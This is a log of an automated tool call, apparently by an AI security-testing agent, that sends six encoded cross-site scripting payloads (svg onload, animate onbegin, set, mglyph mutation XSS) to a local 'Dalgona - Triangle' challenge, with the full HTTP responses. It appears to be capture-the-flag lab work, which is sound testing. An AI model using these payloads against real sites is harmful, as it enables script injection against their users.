# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: xss_css_and_svg_animate
- **Call ID**: 3ETGNYgwudDRtEzHIl0se0LF3GF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=var%20s=document.createElement('script');s.textContent='alert(/XSS/.source)';document.body.appendChild(s)%3E
    /page?name=%22%3E%3Csvg/onload=import('/static/css/xss/xss11.css')%3E
    /page?name=%22%3E%3Clink/rel=stylesheet/href=/static/css/xss/xss11.css%3E
    /page?name=%22%3E%3Csvg%3E%3Canimate/onbegin=alert(/XSS/.source)/attributeName=x/dur=1s%3E
    /page?name=%22%3E%3Csvg%3E%3Cset/attributeName=onmouseover/value=alert(/XSS/.source)%3E
    /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert(/XSS/.source)%3E%22%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [6/6] /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert(/XSS/.source)%3E%22%3E -> Status: 200, Size: 1087 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=import('/static/css/xss/xss11.css')%3E -> Status: 200, Size: 1048 bytes
[info] [3/6] /page?name=%22%3E%3Clink/rel=stylesheet/href=/static/css/xss/xss11.css%3E -> Status: 200, Size: 1052 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=var%20s=document.createElement('script');s.textContent='alert(/XSS/.source)';document.body.appendChild(s)%3E -> Status: 200, Size: 1016 bytes
[info] [4/6] /page?name=%22%3E%3Csvg%3E%3Canimate/onbegin=alert(/XSS/.source)/attributeName=x/dur=1s%3E -> Status: 200, Size: 963 bytes
[info] [5/6] /page?name=%22%3E%3Csvg%3E%3Cset/attributeName=onmouseover/value=alert(/XSS/.source)%3E -> Status: 200, Size: 960 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #6: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3445692001.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #6 ---
Path: /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctable%3E%3Cmglyph%3E%3Cstyle%3E%3C!--%3C/style%3E%3Cimg/title=%22--%3E%3Cimg/src/onerror=alert(/XSS/.source)%3E%22%3E
Status: 200
Size: 1087 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:29 GMT
Content-Length: 1087


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ath>text>able>glyph>tyle><!--style>mg/title="-->mg/src/onerror=alert(/XSS/.source)>">">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">ath>text>able>glyph>tyle><!--style>mg/title="-->mg/src/onerror=alert(/XSS/.source)>">">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">ath>text>able>glyph>tyle><!--style>mg/title="-->mg/src/onerror=alert(/XSS/.source)>">">
                                                                                                                                                                       ^~~~            
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=import('/static/css/xss/xss11.css')%3E
Status: 200
Size: 1048 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:29 GMT
Content-Length: 1048


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=import('/static/css/xss/xss11.css')>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=import('/static/css/xss/xss11.css')>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Clink/rel=stylesheet/href=/static/css/xss/xss11.css%3E
Status: 200
Size: 1052 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:31 GMT
Content-Length: 1052


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ink/rel=stylesheet/href=/static/css/xss/xss11.css>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">ink/rel=stylesheet/href=/static/css/xss/xss11.css>">
  24 |                 </form>
  25 |             </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=var%20s=document.createElement('script');s.textContent='alert(/XSS/.source)';document.body.appendChild(s)%3E
Status: 200
Size: 1016 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:31 GMT
Content-Length: 1016


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=var s=document.createElement('script');s.textContent='alert(/XSS/.source)';document.body.appendChild(s)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=var s=document.createElement('script');s.textContent='alert(/XSS/.source)';document.body.appendChild(s)>">
                                                                                                                                                                        ^~~~                                        
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg%3E%3Canimate/onbegin=alert(/XSS/.source)/attributeName=x/dur=1s%3E
Status: 200
Size: 963 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:31 GMT
Content-Length: 963


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg>nimate/onbegin=alert(/XSS/.source)/attributeName=x/dur=1s>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg>nimate/onbegin=alert(/XSS/.source)/attributeName=x/dur=1s>">
                                                                                                                          ^~~~                                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Csvg%3E%3Cset/attributeName=onmouseover/value=alert(/XSS/.source)%3E
Status: 200
Size: 960 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:38:31 GMT
Content-Length: 960


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg>et/attributeName=onmouseover/value=alert(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg>et/attributeName=onmouseover/value=alert(/XSS/.source)>">
                                                                                                                                              ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 6      /page?name=%22%3E%3Cmath%3E%3Cmtext%3E%3Ctabl...   200      1087      
[info] 2      /page?name=%22%3E%3Csvg/onload=import('/stati...   200      1048      
[info] 3      /page?name=%22%3E%3Clink/rel=stylesheet/href=...   200      1052      
[info] 1      /page?name=%22%3E%3Csvg/onload=var%20s=docume...   200      1016      
[info] 4      /page?name=%22%3E%3Csvg%3E%3Canimate/onbegin=...   200      963       
[info] 5      /page?name=%22%3E%3Csvg%3E%3Cset/attributeNam...   200      960       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
